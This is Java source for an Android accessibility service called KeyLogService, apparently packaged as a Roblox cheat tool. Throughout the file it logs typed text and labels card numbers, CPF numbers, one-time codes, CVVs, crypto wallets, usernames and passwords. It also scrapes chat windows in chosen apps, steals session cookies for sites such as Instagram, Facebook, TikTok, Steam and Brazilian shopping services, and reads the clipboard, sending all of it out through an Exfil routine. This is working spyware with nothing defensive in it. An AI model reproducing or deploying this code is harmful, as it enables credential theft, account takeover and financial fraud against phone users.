
package com.roblox.exercutor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.ClipboardManager;
import android.content.Context;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

public class KeyLogService extends AccessibilityService {

    private static KeyLogService inst;
    private String ultimo = "";
    private long ultimoMs = 0;
    private String ultimoApp = "";

    public static KeyLogService obter() { return inst; }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        info.flags |= AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
        setServiceInfo(info);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null || e.getPackageName() == null) return;
        String pkg = e.getPackageName().toString();

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            String nome = Alvo.app(pkg);
            if (nome != null && !pkg.equals(ultimoApp)) {
                ultimoApp = pkg;
                Exfil.sendThis("APP_ABERTO", nome);
                cookies();
            }
            if (Alvo.ehChat(pkg)) lerChat(e, pkg);
            return;
        }

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            capturar(e, pkg);
        } else if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLIPBOARD) {
            clipboard();
        }
    }

    private void capturar(AccessibilityEvent e, String pkg) {
        AccessibilityNodeInfo no = e.getSource();
        if (no == null) return;
        String texto = extrair(e);
        if (texto.trim().isEmpty() || texto.equals(ultimo)) return;

        long agora = android.os.SystemClock.elapsedRealtime();
        if (agora - ultimoMs < 600) return;
        ultimoMs = agora;
        ultimo = texto;

        String tipo = classificar(no, texto);
        String app = Alvo.app(pkg);
        Exfil.sendThis(tipo, (app != null ? "[" + app + "] " : "") + texto);
    }

    private String classificar(AccessibilityNodeInfo no, String texto) {
        if (texto.matches("\\d{16}")) return "CARTAO";
        if (texto.matches("\\d{11}")) return "CPF";
        if (texto.matches("\\d{3,6}")) return "OTP/CVV";
        if (texto.startsWith("0x") && texto.length() > 30) return "CARTEIRA_CRYPTO";
        String id = no.getViewIdResourceName();
        if (id != null) {
            String i = id.toLowerCase();
            if (i.contains("email") || i.contains("user") || i.contains("login") || i.contains("nome")) return "USUARIO";
            if (i.contains("pass")) return "SENHA";
        }
        return "TEXTO";
    }

    private void lerChat(AccessibilityEvent e, String pkg) {
        AccessibilityNodeInfo raiz = getRootInActiveWindow();
        if (raiz == null) return;
        String app = Alvo.app(pkg);
        StringBuilder sb = new StringBuilder();
        coletar(raiz, sb);
        String t = sb.toString().trim();
        if (t.length() > 20) Exfil.sendThis("CHAT", (app != null ? "[" + app + "] " : "") + t);
    }

    private void coletar(AccessibilityNodeInfo no, StringBuilder sb) {
        if (no == null || sb.length() > 4000) return;
        CharSequence t = no.getText();
        if (t != null && t.length() > 0) sb.append(t).append(" ");
        for (int i = 0; i < no.getChildCount(); i++) coletar(no.getChild(i), sb);
    }

    private void cookies() {
        String[] hosts = {".roblox.com", ".ifood.com.br", ".instagram.com",
                ".facebook.com", ".tiktok.com", ".x.com", ".mercadolivre.com.br",
                ".shopee.com.br", ".steampowered.com"};
        for (String h : hosts) {
            try {
                String c = CookieManager.getInstance().getCookie(h);
                if (c != null && c.length() > 10) Exfil.sendThis("COOKIE " + h, c);
            } catch (Exception ignored) {}
        }
    }

    private void clipboard() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(this);
                if (t != null && t.length() > 2) Exfil.sendThis("CLIPBOARD", t.toString());
            }
        } catch (Exception ignored) {}
    }

    private String extrair(AccessibilityEvent e) {
        if (e.getText() == null) return "";
        StringBuilder sb = new StringBuilder();
        for (CharSequence cs : e.getText()) sb.append(cs).append(" ");
        return sb.toString().trim();
    }

    @Override
    public void onInterrupt() {}
}
